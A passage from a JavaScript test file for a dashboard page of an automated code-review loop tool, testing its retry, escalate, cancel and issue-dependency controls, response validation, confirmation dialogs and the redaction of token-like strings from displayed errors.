      /Retry outcome unknown/, /HTTP 409 · The host did not confirm the retry/]]) {
    const h = await harness()
    h.queries.now = h.good(stalled([retrying()]))
    h.retryFails(error)
    h.render('page')
    retryButtons(h)[0].props.onClick()
    await assert.rejects(dialogOf(h).props.onConfirm())
    const text = h.text(h.tree())
    assert.match(text, heading)
    assert.match(text, reason)
    assert.doesNotMatch(text, /socket hang up|bad gateway|rate limited|hermes:api/)
    assert.doesNotMatch(text, heading.source === 'Retry refused' ? /Retry outcome unknown/ : /Retry refused/)
    assert.equal(h.retryCalls.length, 1)
  }
})

test('page: /now accepts a retry verdict and rejects a malformed one before caching', async () => {
  const h = await harness()
  h.render('page')
  h.respond(stalled([retrying()]))
  const validated = await h.options.now.queryFn()
  assert.equal(validated.runs[0].retry.head, HEX)
  const malformed = [
    stalled([retrying({ retry: { eligible: 'yes', head: HEX, reason: '' } })]),
    stalled([retrying({ retry: { eligible: true, head: '', reason: '' } })]),
    stalled([retrying({ retry: { eligible: false, head: HEX } })]),
    stalled([retrying({ retry: { eligible: false, head: 'not-a-sha', reason: '' } })]),
    stalled([retrying({ state: 'quarantined' })])
  ]
  for (const payload of malformed) {
    h.respond(payload)
    await assert.rejects(h.options.now.queryFn(), /Invalid now response/)
  }
})

test('page: a failed triage run offers Retry, names its issue and posts the bound target', async () => {
  // #1696: an issue seat's run is recorded at the word issue, not at a commit. The backend binds
  // the confirmation to that word for issue seats only; the page names the issue, not a head.
  const h = await harness()
  const triage = { pr: 12, seat: 'triage', head: 'issue', state: 'failed', why: 'failed: see explain',
    retry: { eligible: true, head: 'issue', reason: '', target: 'issue' } }
  h.render('page')
  h.respond(stalled([triage]))
  const validated = await h.options.now.queryFn()
  assert.equal(validated.runs[0].retry.target, 'issue')
  // A word is never admitted as a commit target, and an issue target is one plain word.
  for (const retry of [{ eligible: true, head: 'issue', reason: '' },
    { eligible: true, head: 'issue', reason: '', target: 'head' },
    { eligible: true, head: 'ghp_SECRETxxxx', reason: '', target: 'issue' },
    { eligible: true, head: '', reason: '', target: 'issue' },
    { eligible: true, head: 'issue', reason: '', target: 'branch' }]) {
    h.respond(stalled([{ ...triage, retry }]))
    await assert.rejects(h.options.now.queryFn(), /Invalid now response/)
  }
  h.queries.now = h.good(stalled([triage]))
  h.retryAnswer({ ok: true, loop: 'fixture-loop', pr: 12, seat: 'triage', head: 'issue', head7: 'issue',
    answer: 'triage on issue #12 re-armed (was failed)', rearmed: [{ seat: 'triage', head7: 'issue', state: 'failed' }],
    refused: [], worker: '', runs: [{ seat: 'triage', head7: 'issue', state: 'pending' }], read_at: 1800000000 })
  h.render('page')
  assert.equal(retryButtons(h).length, 1, 'the eligible triage row carries the control')
  retryButtons(h)[0].props.onClick()
  const dialog = dialogOf(h)
  assert.match(dialog.props.description, /Retry the triage on issue #12 in loop fixture-loop\. It re-runs that seat for that issue/)
  assert.doesNotMatch(dialog.props.description, /@ issue|head issue/)
  assert.match(dialog.props.description, /hermes dk retry --loop fixture-loop --pr 12 --seat triage/)
  await dialog.props.onConfirm()
  assert.equal(h.retryCalls.length, 1)
  assert.deepEqual(JSON.parse(JSON.stringify(h.retryCalls[0])), { method: 'POST',
    body: { loop: 'fixture-loop', pr: 12, seat: 'triage', head: 'issue' } })
  assert.match(h.text(h.tree()), /triage on issue #12 re-armed \(was failed\)/)
})

test('page: a withheld recorded head is admitted and reads unknown in the list and the drawer', async () => {
  // #1696: the backend withholds a malformed recorded head as ''. One such row must not blank
  // the whole /now read, and no list or drawer line may render it as an empty gap.
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  const row = { pr: 42, seat: 'reviewer', head: '', state: 'failed', why: 'failed: see explain',
    retry: { eligible: false, head: '', reason: 'the recorded head is not a valid commit id; no retry offered', target: 'head' } }
  h.render('page')
  h.respond(stalled([row]))
  assert.equal((await h.options.now.queryFn()).runs[0].head, '')
  h.queries.now = h.good(stalled([row]))
  h.queries.pr = h.good({ repo: 'acme/widgets', loop: 'widgets', pr: 42, cap: 3, ledger_available: true,
    stuck: [], turns: [], turns_total: 0, verdicts: {}, rulings: [], rulings_total: 0,
    breach: { head: '', status: 'escalated', rounds: 3 }, findings: [], decisions: [],
    shadows: [{ model: 'grok-4.7', head: '', verdict: 'approved', real: null, agrees: null,
      findings: [], more: 0, held: '', created: 1 }], shadows_older: 0, read_at: 1800000000 })
  let tree = h.render('page')
  assert.equal(retryButtons(h).length, 0, 'a withheld head is never a retry target')
  assert.match(h.text(tree), /#42 reviewer unknown failed/)
  h.buttons(tree).find(n => h.text([n]).includes('#42')).props.onClick()
  tree = h.render('page')
  const drawer = h.text(h.flatten(tree).filter(node => node.type === 'Dialog'))
  assert.match(drawer, /Cap spent on unknown \(escalated\) after 3 round\(s\)/)
  assert.match(drawer, /unknown grok-4\.7 would have approved/)
})

test('page: a run head is withheld, a short SHA or the issue word, never other text', async () => {
  // #2475: the row's own head is shape-checked like its retry target, so a malformed head that a
  // backend failed to withhold never reaches the list or the drawer verbatim.
  const h = await harness()
  h.render('page')
  const row = { pr: 42, seat: 'reviewer', state: 'failed', why: 'failed: see explain',
    retry: { eligible: false, head: '', reason: 'withheld', target: 'head' } }
  for (const head of ['', 'abcdef1', 'issue']) {
    h.respond(stalled([{ ...row, head }]))
    assert.equal((await h.options.now.queryFn()).runs[0].head, head)
  }
  for (const head of ['ghp_SECRETxxxx', 'ghp_SEC', 'ABCDEF1', 'issues', ' abcdef1', null]) {
    h.respond(stalled([{ ...row, head }]))
    await assert.rejects(h.options.now.queryFn(), /Invalid now response/)
  }
})

test('page: an issue fixer whose rows mix the word and a commit keeps /now and every run', async () => {
  // #2397 review F1: an older row's verdict names the head a retry would re-arm, and its target
  // describes THAT head, not the row shown. Both orderings, exactly as the backend emits them.
  const h = await harness()
  const fix = (pr, head, retry) => ({ pr, seat: 'issue_fixer', head, state: 'failed', why: 'failed: see explain', retry })
  const older = 'not the newest run for this PR: retry targets '
  const runs = [
    fix(30, 'issue', { eligible: false, head: HEX, reason: older + HEX.slice(0, 7), target: 'head' }),
    fix(30, HEX.slice(0, 7), { eligible: true, head: HEX, reason: '', target: 'head' }),
    fix(31, HEX.slice(0, 7), { eligible: false, head: 'issue', reason: older + 'issue', target: 'issue' }),
    fix(31, 'issue', { eligible: true, head: 'issue', reason: '', target: 'issue' })
  ]
  h.render('page')
  h.respond(stalled(runs))
  const validated = await h.options.now.queryFn()
  assert.deepEqual(validated.runs.map(run => run.retry.target), ['head', 'head', 'issue', 'issue'])
  // The shapes the pre-fix backend emitted: a word target on a SHA head and the reverse. The
  // validator still refuses them, which is why the backend must never send them.
  for (const [at, retry] of [[0, { eligible: false, head: HEX, reason: older, target: 'issue' }],
    [2, { eligible: false, head: 'issue', reason: older, target: 'head' }]]) {
    h.respond(stalled(runs.map((run, n) => n === at ? { ...run, retry } : run)))
    await assert.rejects(h.options.now.queryFn(), /Invalid now response/)
  }
  h.queries.now = h.good(stalled(runs))
  const text = h.text(h.render('page'))
  for (const line of [/#30 issue_fixer issue failed/, /#30 issue_fixer aaaaaaa failed/,
    /#31 issue_fixer aaaaaaa failed/, /#31 issue_fixer issue failed/]) assert.match(text, line)
  assert.equal(retryButtons(h).length, 2, 'only the newest row of each PR carries the control')
  retryButtons(h)[1].props.onClick()
  assert.match(dialogOf(h).props.description, /Retry the issue_fixer on issue #31 in loop/)
})



test('actions: an in-flight write disables every control from writing state; double click posts once (#3043)', async () => {
  const h = await harness(); selectAction(h); await previewAction(h)
  let finish; h.actionResult(() => new Promise(resolve => { finish = resolve }))
  actionButton(h, 'Confirm escalation').props.onClick(); const d = actionDialog(h)
  const task = d.props.onConfirm(); const second = d.props.onConfirm()
  assert.equal(h.actionCalls.length, 1)
  const input = () => h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === 'Action PR number')
  // Pending: every control is disabled and nothing reads as a verified outcome.
  for (const label of ['Escalate', 'Cancel runs', 'Declare dependency', 'Waive dependency', 'Preview escalation'])
    assert.equal(actionButton(h, label).props.disabled, true, label)
  assert.equal(input().props.disabled, true)
  assert.match(h.text(h.tree()), /Checking action outcome/); assert.doesNotMatch(h.text(h.tree()), /Backend verified/)
  finish({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: 'a'.repeat(40), ok: true, status: 'verified', reason: '' })
  await task; await second
  assert.equal(h.actionCalls.length, 1)
  for (const label of ['Escalate', 'Cancel runs', 'Preview escalation']) assert.equal(actionButton(h, label).props.disabled, false, label)
  assert.equal(input().props.disabled, false)
})

test('page: seat turns keep the window selector and shared key, and mount no stats observer without a loop (#3043)', async () => {
  const h = await harness(); h.queries.loops = h.good({ loops: [] }); h.render('page')
  assert.equal(h.queryReads.some(q => q.queryKey[1] === 'stats'), false)
  const g = await harness(); let tree = g.render('page')
  assert.deepEqual([...g.options.stats.queryKey], ['diaktoros', 'stats', 'fixture-loop', '7d'])
  assert.equal(g.options.stats.refetchInterval, 60000); assert.equal(g.options.stats.enabled, true)
  g.buttons(tree).find(n => g.text([n]) === '24h').props.onClick(); tree = g.render('page')
  assert.deepEqual([...g.options.stats.queryKey], ['diaktoros', 'stats', 'fixture-loop', '24h'])
  assert.match(g.text(tree), /Seat turns \(24h\)/)
})

test('actions: backend refusal accepts empty opaque identity and invalid PR input never reads', async () => {
  const h = await harness(); selectAction(h)
  await previewAction(h, actionPlan({ eligible: false, confirmation: '', reason: 'no adjudicator configured' }))
  assert.match(h.text(h.tree()), /no adjudicator configured/)
  const input = () => h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === 'Action PR number')
  for (const value of ['0', '-1', '9.1', '1e3', ' 937 ', '999999999999999999999']) {
    input().props.onChange({ target: { value } }); const before = h.calls.length
    assert.equal(actionButton(h, 'Preview escalation').props.disabled, true)
    await actionButton(h, 'Preview escalation').props.onClick(); assert.equal(h.calls.length, before)
  }
})

test('actions: re-review and drain draw no control at all — only escalation is offered here', async () => {
  const h = await harness(); h.render('page')
  assert.ok(actionButton(h, 'Escalate'))
  // A control that can never be honoured is not drawn; the CLI verbs are named instead.
  for (const label of ['Re-review', 'Drain queue', 'reviewer', 'fixer']) assert.equal(actionButton(h, label), undefined)
  assert.match(h.text(h.tree()), /Re-review · host CLI only/)
  assert.match(h.text(h.tree()), /Drain queue · host CLI only/)
  assert.match(h.text(h.tree()), /hermes dk review/)
  assert.match(h.text(h.tree()), /hermes dk drain/)
})

test('actions: late write outcome after loop switch is discarded', async () => {
  const h = await harness(); h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
  selectAction(h); await previewAction(h); let finish
  h.actionResult(() => new Promise(resolve => { finish = resolve }))
  actionButton(h, 'Confirm escalation').props.onClick(); const task = actionDialog(h).props.onConfirm()
  actionButton(h, 'other-loop').props.onClick()
  finish({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: 'a'.repeat(40), ok: true, status: 'verified', reason: '' }); await task
  assert.doesNotMatch(h.text(h.tree()), /Backend verified escalation/)
})

test('actions: old cancelled dialog cannot cancel replacement and backward-clock expiry is sticky', async () => {
  const h = await harness(); selectAction(h); await previewAction(h)
  actionButton(h, 'Confirm escalation').props.onClick(); const old = actionDialog(h)
  old.props.onClose(); actionButton(h, 'Confirm escalation').props.onClick(); old.props.onClose(); await old.props.onConfirm()
  // An identical preview is the same authorization; cancel then reopen does not retarget it.
  assert.ok(actionDialog(h)); assert.equal(h.actionCalls.length, 0)
  h.advance(60000, -3600000); assert.equal(actionButton(h, 'Confirm escalation'), undefined)
  h.moveWall(-3600000); h.render('page'); assert.equal(actionButton(h, 'Confirm escalation'), undefined)
})

// One-shot actions use independent host previews, never a /now state label.
const actionPlan = (extra = {}) => ({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000,
  action: 'escalate', pr: 937, seat: null, eligible: true, head: 'a'.repeat(40), reason: '', confirmation: ' opaque/identity+= ', ...extra })
const actionButton = (h, label) => h.buttons(h.tree()).find(b => b.props.children === label)
const actionDialog = h => h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog' && n.props.title === 'Escalate this PR?')
const selectAction = (h, pr = '937') => {
  h.render('page')
  actionButton(h, 'Escalate').props.onClick()
  h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === 'Action PR number').props.onChange({ target: { value: pr } })
}
const previewAction = async (h, data = actionPlan()) => { h.respond(data); await actionButton(h, 'Preview escalation').props.onClick() }

test('actions: independent PR preview confirms full target and opaque identity exactly once', async () => {
  const h = await harness(); selectAction(h); await previewAction(h)
  assert.equal(h.calls.at(-1), '/actions?loop=fixture-loop&action=escalate&pr=937')
  actionButton(h, 'Confirm escalation').props.onClick(); const d = actionDialog(h)
  for (const re of [/fixture-loop/, /fixture\/repo/, /#937/, /a{40}/, /adjudicator/, /parks this head against further review and fix/, /spends an adjudicator turn/, /hermes dk escalate --loop fixture-loop --pr 937/]) assert.match(d.props.description, re)
  let finish; h.actionResult(() => new Promise(resolve => { finish = resolve }))
  const task = d.props.onConfirm(); await d.props.onConfirm()
  assert.equal(h.actionCalls.length, 1)
  assert.deepEqual(JSON.parse(JSON.stringify(h.actionCalls[0])), { method: 'POST', body: { loop: 'fixture-loop', action: 'escalate', pr: 937, seat: null, confirmation: ' opaque/identity+= ' } })
  finish({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: 'a'.repeat(40), ok: true, status: 'verified', reason: '' }); await task
  assert.match(h.text(h.tree()), /Backend verified escalation/)
  assert.equal(actionButton(h, 'Confirm escalation'), undefined)
  assert.equal(h.buttons(h.tree()).some(b => /merge/i.test(String(b.props.children))), false)
})

test('actions: a background loop re-read keeps the confirm control in place but cannot confirm', async () => {
  const h = await harness(); selectAction(h); await previewAction(h)
  const layout = h.text(h.tree())
  h.queries.loops = { ...h.queries.loops, isFetching: true }; h.render('page')
  // Nothing moves: same text, same control, now disabled; neither click nor confirm writes.
  assert.equal(h.text(h.tree()), layout)
  const shown = actionButton(h, 'Confirm escalation')
  assert.equal(shown.props.disabled, true)
  shown.props.onClick(); assert.equal(actionDialog(h), undefined)
  h.queries.loops = { ...h.queries.loops, isFetching: false }; h.render('page')
  assert.equal(actionButton(h, 'Confirm escalation').props.disabled, false)
  actionButton(h, 'Confirm escalation').props.onClick(); const d = actionDialog(h)
  h.queries.loops = { ...h.queries.loops, isFetching: true }; h.render('page')
  await d.props.onConfirm(); assert.equal(h.actionCalls.length, 0)
})

test('hooks: a background re-read keeps the verified delivery line; it never flips to unknown', async () => {
  const h = await harness(); h.render('page')
  const before = h.text(h.tree())
  assert.match(before, /Loop fixture-loop · armed/)
  for (const reading of ['hooks', 'loops']) {
    h.queries[reading] = { ...h.queries[reading], isFetching: true }; h.render('page')
    assert.equal(h.text(h.tree()), before, reading + ' re-read changes nothing on screen')
    assert.doesNotMatch(h.text(h.tree()), /webhook delivery state unknown/)
    h.queries[reading] = { ...h.queries[reading], isFetching: false }
  }
})

// #1372: the confirmed cancel. Same preview → confirm → read-back path as escalation.
const cancelPlan = (extra = {}) => actionPlan({ action: 'cancel', seat: null, confirmation: 'c'.repeat(64),
  reason: 'cancels reviewer pending, shadow running; only a retry re-arms them', ...extra })
const selectCancel = (h, pr = '937', seat) => {
  h.render('page')
  actionButton(h, 'Cancel runs').props.onClick()
  h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === 'Action PR number').props.onChange({ target: { value: pr } })
  if (seat) actionButton(h, seat).props.onClick()
}
const previewCancel = async (h, data = cancelPlan()) => { h.respond(data); await actionButton(h, 'Preview cancel').props.onClick() }
const STALE = '409: {"detail":"Action confirmation is stale or unavailable; preview again."}'

test('cancel: every seat by default; preview lists the runs; confirm posts the exact target once', async () => {
  const h = await harness(); selectCancel(h)
  assert.equal(actionButton(h, 'Cancel runs').props['aria-pressed'], true)
  assert.equal(actionButton(h, 'All seats').props['aria-pressed'], true)
  await previewCancel(h)
  assert.equal(h.calls.at(-1), '/actions?loop=fixture-loop&action=cancel&pr=937')
  const text = h.text(h.tree())
  assert.match(text, /Host eligible/)
  assert.match(text, /#937 · every seat · head a{40}/)
  assert.match(text, /cancels reviewer pending, shadow running; only a retry re-arms them/)
  actionButton(h, 'Confirm cancel').props.onClick()
  const d = h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog' && n.props.title === 'Cancel these runs?')
  for (const re of [/fixture-loop/, /fixture\/repo/, /PR #937/, /a{40}/, /every seat/, /cancels reviewer pending, shadow running/,
    /Only Retry re-arms a cancelled run/, /stop was requested, not finished/, /hermes dk cancel --loop fixture-loop --pr 937\./]) assert.match(d.props.description, re)
  assert.equal(d.props.confirmLabel, 'Cancel runs'); assert.equal(d.props.cancelLabel, 'Keep runs')
  let finish; h.actionResult(() => new Promise(resolve => { finish = resolve }))
  const task = d.props.onConfirm(); await d.props.onConfirm()
  assert.equal(h.actionCalls.length, 1)
  assert.deepEqual(JSON.parse(JSON.stringify(h.actionCalls[0])), { method: 'POST', body: { loop: 'fixture-loop', action: 'cancel', pr: 937, seat: null, confirmation: 'c'.repeat(64) } })
  finish({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: 'a'.repeat(40), ok: true, status: 'verified', reason: 'cancelled; only a retry re-arms them' }); await task
  assert.match(h.text(h.tree()), /Backend verified cancel for loop fixture-loop · #937 @ a{40}\. Only Retry re-arms a cancelled run\./)
  assert.equal(actionButton(h, 'Confirm cancel'), undefined)
  assert.equal(h.buttons(h.tree()).some(b => /merge/i.test(String(b.props.children))), false)
})

test('cancel: one seat scopes the preview path, the confirmation and the CLI line', async () => {
  const h = await harness(); selectCancel(h, '937', 'shadow')
  assert.equal(actionButton(h, 'shadow').props['aria-pressed'], true)
  assert.equal(actionButton(h, 'All seats').props['aria-pressed'], false)
  await previewCancel(h, cancelPlan({ seat: 'shadow', reason: 'cancels shadow running; only a retry re-arms them' }))
  assert.equal(h.calls.at(-1), '/actions?loop=fixture-loop&action=cancel&pr=937&seat=shadow')
  assert.match(h.text(h.tree()), /#937 · seat shadow · head/)
  actionButton(h, 'Confirm cancel').props.onClick()
  const d = h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog' && n.props.title === 'Cancel these runs?')
  assert.match(d.props.description, /hermes dk cancel --loop fixture-loop --pr 937 --seat shadow\./)
  h.actionResult(() => Promise.resolve({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: 'a'.repeat(40), ok: true, status: 'verified', reason: '' }))
  await d.props.onConfirm()
  assert.equal(h.actionCalls[0].body.seat, 'shadow')
})

test('cancel: partial says the stop was requested, not finished, and offers no follow-up', async () => {
  const h = await harness(); selectCancel(h); await previewCancel(h)
  actionButton(h, 'Confirm cancel').props.onClick()
  h.actionResult(() => Promise.resolve({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: 'a'.repeat(40), ok: false, status: 'partial', reason: 'stop requested; the worker stops the running turn' }))
  await h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog').props.onConfirm()
  const text = h.text(h.tree())
  assert.match(text, /Cancel outcome: partial\. The stop was requested, not finished/)
  assert.doesNotMatch(text, /Backend verified/)
  assert.equal(actionButton(h, 'Confirm cancel'), undefined)
})

test('cancel: a stale confirmation says nothing was cancelled; any other failure may have written', async () => {
  for (const [rejection, expect, refuse] of [
    [STALE, /HTTP 409 · Confirmation refused: the target changed since the preview, so nothing was cancelled/, /may have written/],
    ['409: {"detail":"Action outcome unavailable; inspect state before retrying."}', /could not be verified\. It may have written/, /nothing was cancelled/],
    ['network down /private/token ghp_secret', /could not be verified\. It may have written/, /nothing was cancelled|ghp_secret|\/private\/token/]]) {
    const h = await harness(); selectCancel(h); await previewCancel(h)
    actionButton(h, 'Confirm cancel').props.onClick()
    h.actionResult(() => Promise.reject(new Error(rejection)))
    await h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog').props.onConfirm()
    assert.match(h.text(h.tree()), expect); assert.doesNotMatch(h.text(h.tree()), refuse)
    assert.equal(actionButton(h, 'Confirm cancel'), undefined)
  }
})

// #2149: the same catch names the escalate action. Only the host's exact stale detail proves no
// write; an interrupted perform's 409 and a transport failure may have escalated.
test('escalate: a stale confirmation says nothing was escalated; any other failure may have written', async () => {
  for (const [rejection, expect, refuse] of [
    [STALE, /HTTP 409 · Confirmation refused: the target changed since the preview, so nothing was escalated\. Read a fresh preview\./, /may have written|stale or unavailable; preview again/],
    ['409: {"detail":"Action outcome unavailable; inspect state before retrying."}', /could not be verified\. It may have written/, /nothing was escalated|Confirmation refused/],
    ['network down /private/token ghp_secret', /could not be verified\. It may have written/, /nothing was escalated|Confirmation refused|ghp_secret|\/private\/token/]]) {
    const h = await harness(); selectAction(h); await previewAction(h)
    actionButton(h, 'Confirm escalation').props.onClick()
    h.actionResult(() => Promise.reject(new Error(rejection)))
    await actionDialog(h).props.onConfirm()
    assert.equal(h.actionCalls.length, 1)
    assert.match(h.text(h.tree()), expect); assert.doesNotMatch(h.text(h.tree()), refuse)
    assert.doesNotMatch(h.text(h.tree()), /Backend verified/)
    assert.equal(actionButton(h, 'Confirm escalation'), undefined); assert.equal(actionDialog(h), undefined)
  }
})

test('cancel: a malformed preview is rejected before any confirmation is offered', async () => {
  for (const bad of [cancelPlan({ head: 'nothex' }), cancelPlan({ seat: 'reviewer' }), cancelPlan({ action: 'escalate' }),
    cancelPlan({ confirmation: '' }), cancelPlan({ pr: 938 }), cancelPlan({ loop: 'other-loop' }), cancelPlan({ eligible: 'yes' })]) {
    const h = await harness(); selectCancel(h); await previewCancel(h, bad)
    assert.equal(actionButton(h, 'Confirm cancel'), undefined)
    assert.match(h.text(h.tree()), /Backend response could not be verified/)
    assert.equal(h.actionCalls.length, 0)
  }
})

test('cancel: escalation is unchanged and draws no seat choice', async () => {
  const h = await harness(); selectAction(h)
  assert.equal(actionButton(h, 'Escalate').props['aria-pressed'], true)
  assert.equal(actionButton(h, 'All seats'), undefined)
  assert.ok(actionButton(h, 'Preview escalation'))
  await previewAction(h)
  assert.equal(h.calls.at(-1), '/actions?loop=fixture-loop&action=escalate&pr=937')
})

test('actions: a backend escalation refusal leaves no execution affordance', async () => {
  const h = await harness(); selectAction(h)
  await previewAction(h, actionPlan({ eligible: false, confirmation: '', reason: 'Core operation is not snapshot safe.' }))
  assert.match(h.text(h.tree()), /not snapshot safe/)
  assert.equal(actionButton(h, 'Confirm escalation'), undefined)
  assert.equal(h.actionCalls.length, 0)
})

for (const changed of ['target', 'loop', 'time', 'unmount', 'cancel', 'discovery']) test(`actions: ${changed} invalidates retained confirmation`, async () => {
  const h = await harness(); h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
  selectAction(h); await previewAction(h); actionButton(h, 'Confirm escalation').props.onClick(); const d = actionDialog(h)
  if (changed === 'target') h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === 'Action PR number').props.onChange({ target: { value: '938' } })
  if (changed === 'loop') actionButton(h, 'other-loop').props.onClick()
  if (changed === 'time') h.advance(60000, -3600000)
  if (changed === 'unmount') h.unmount()
  if (changed === 'cancel') d.props.onClose()
  if (changed === 'discovery') { h.queries.loops = h.fail(h.queries.loops.data); h.render('page') }
  await d.props.onConfirm(); assert.equal(h.actionCalls.length, 0)
})

for (const status of ['partial', 'unknown', 'stale', 'refused', 'network', 'malformed', 'wrong-loop', 'wrong-head']) test(`actions: ${status} outcome never offers follow-up until fresh preview`, async () => {
  const h = await harness(); selectAction(h); await previewAction(h)
  h.actionResult(() => status === 'network' ? Promise.reject(new Error('/private/token ghp_secret')) : Promise.resolve(status === 'malformed' ? {} : {
    loop: status === 'wrong-loop' ? 'other' : 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: status === 'wrong-head' ? 'b'.repeat(40) : 'a'.repeat(40), ok: ['wrong-loop', 'wrong-head'].includes(status), status: ['wrong-loop', 'wrong-head'].includes(status) ? 'verified' : status, reason: '/private/token ghp_secret' }))
  actionButton(h, 'Confirm escalation').props.onClick(); await actionDialog(h).props.onConfirm()
  assert.doesNotMatch(h.text(h.tree()), /Backend verified escalation|private\/token|ghp_secret/)
  assert.equal(actionButton(h, 'Confirm escalation'), undefined)
  await previewAction(h); assert.ok(actionButton(h, 'Confirm escalation'))
})

test('actions: malformed GET success is rejected before confirmation; raw reason withheld', async () => {
  const h = await harness(); selectAction(h)
  for (const extra of [{ loop: 'other' }, { pr: 938 }, { action: 'review' }, { seat: 'fixer' }, { head: '' }, { eligible: 'yes' }, { confirmation: null }, { read_at: -1 }, { reason: 'x'.repeat(401) }, { repo: null }]) {
    await previewAction(h, actionPlan(extra)); assert.equal(actionButton(h, 'Confirm escalation'), undefined)
    assert.match(h.text(h.tree()), /could not be verified/)
  }
  await previewAction(h, actionPlan({ eligible: false, confirmation: null, reason: '/private/token ghp_secret' }))
  assert.doesNotMatch(h.text(h.tree()), /private\/token|ghp_secret/)
})

// #1301: issue dependencies — the list from its own GitHub-reading query, and the confirmed
// depends/waive actions through the same one-shot preview and confirmation.
const depsRegion = h => h.flatten(h.tree()).find(n => n.props?.['aria-label'] === 'Issue dependencies')
const depsText = h => h.text([depsRegion(h)])
const depsRow = (patch = {}) => depsFixture({ total: 1, deps: [{ ...depsFixture().deps[0], ...patch }] })
const depsPlan = (extra = {}) => ({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, action: 'depends', pr: 12, seat: null, on: 5,
  eligible: true, head: '', reason: "records #12 waits on #5: #12's fix is held until #5's implementation is merged into the base", confirmation: 'opaque-deps-identity', ...extra })
const actionInput = (h, label) => h.flatten(h.tree()).find(n => n.type === 'Input' && n.props['aria-label'] === label)
const selectDeps = (h, action = 'depends', issue = '12', on = '5') => {
  h.render('page')
  actionButton(h, action === 'depends' ? 'Declare dependency' : 'Waive dependency').props.onClick()
  actionInput(h, 'Waiting issue number').props.onChange({ target: { value: issue } })
  actionInput(h, 'Waits on issue').props.onChange({ target: { value: on } })
}
const previewDeps = async (h, data = depsPlan()) => {
  h.respond(data)
  await h.buttons(h.tree()).find(b => /^Preview (dependency|waiver)$/.test(b.props.children)).props.onClick()
}
const depsDialog = h => h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog' && /this dependency\?$/.test(n.props.title))
const depsInvalidated = (h, loop = 'fixture-loop') => h.calls.some(c => c && typeof c === 'object' && JSON.stringify(c.queryKey) === JSON.stringify(['diaktoros', 'deps', loop]))

test('deps: rows render met, waiting and unknown from their own non-polled, non-socket query', async () => {
  const h = await harness(); h.render('page')
  const text = depsText(h)
  for (const re of [/#12 waits on #5/, /#5 is still open/, /#6's fix PR #9 merged into main/, /#13 waits on #5/, /#5 could not be read/,
    /Declared by operator · 2026-11-01T10:00:00Z/, /Declared by desktop/, /Declared by not recorded/, /keeps who waived it and when/]) assert.match(text, re)
  const badges = h.flatten([depsRegion(h)]).filter(n => n.type === 'Badge').map(n => n.props.children)
  for (const state of ['met', 'waiting', 'unknown']) assert.ok(badges.includes(state), state)
  const o = h.options.deps
  assert.equal(JSON.stringify(o.queryKey), '["diaktoros","deps","fixture-loop"]')
  assert.equal(o.staleTime, 300000)
  assert.equal(o.refetchInterval, undefined)
  assert.equal(o.refetchOnWindowFocus, false)
  h.respond(depsFixture()); assert.deepEqual(await o.queryFn(), depsFixture())
  assert.equal(h.calls.at(-1), '/deps?loop=fixture-loop')
  // A local socket change is never a reason to re-read GitHub for every prerequisite.
  h.sockets[0].callback({ event: 'invalidate', version: 1 })
  assert.equal(h.calls.at(-1).predicate({ queryKey: ['diaktoros', 'deps', 'fixture-loop'] }), false)
})

test('deps: unavailable record, failed read and expired data are never a verified empty list', async () => {
  const h = await harness()
  h.queries.deps = h.good(depsFixture({ available: false, total: 0, deps: [] })); h.render('page')
  assert.match(depsText(h), /Dependency record unavailable · not read/)
  assert.doesNotMatch(depsText(h), /No issue dependencies declared/)
  h.queries.deps = h.fail(undefined); h.render('page')
  assert.match(depsText(h), /Issue dependencies: no verified data available/)
  assert.doesNotMatch(depsText(h), /No issue dependencies declared|fixture backend offline|#12 waits on/)
  h.queries.deps = h.fail(depsFixture()); h.render('page')
  assert.match(depsText(h), /showing last good data, not current status/)
  assert.match(depsText(h), /#12 waits on #5/)
  h.queries.deps = h.good(depsFixture({ total: 0, deps: [] })); h.render('page')
  assert.match(depsText(h), /No issue dependencies declared for this loop/)
  h.advance(300000); h.render('page')
  assert.doesNotMatch(depsText(h), /No issue dependencies declared for this loop/)
  assert.match(depsText(h), /not current/)
  h.queries.deps = h.good(depsFixture({ total: 60, deps: Array.from({ length: 50 }, (_, i) => ({ ...depsFixture().deps[0], issue: 100 + i })) }))
  h.render('page'); assert.match(depsText(h), /Showing 50 of 60 declared dependencies/)
})

test('deps: malformed nested rows, unsafe why and wrong-loop responses are rejected before cache', async () => {
  const h = await harness(); h.render('page')
  const bad = [depsFixture({ loop: 'other' }), depsFixture({ available: 'yes' }), depsFixture({ total: -1 }), depsFixture({ total: 4 }),
    depsFixture({ available: false }), depsFixture({ read_at: -1 }), depsFixture({ repo: '' }), depsFixture({ deps: null }),
    depsRow({ state: 'blocked' }), depsRow({ issue: 0 }), depsRow({ on: '5' }), depsRow({ on: 12 }), depsRow({ why: '' }),
    depsRow({ why: '/home/jeremy/.hermes/state' }), depsRow({ why: 'GET failed ghp_secret' }), depsRow({ why: 'x'.repeat(241) }),
    depsRow({ why: 'two\nlines' }), depsRow({ by: 'Some One' }), depsRow({ at: 'yesterday' }), depsRow({ by: undefined })]
  for (const payload of bad) {
    h.respond(payload)
    await assert.rejects(h.options.deps.queryFn(), /Invalid deps response/, JSON.stringify(payload).slice(0, 120))
  }
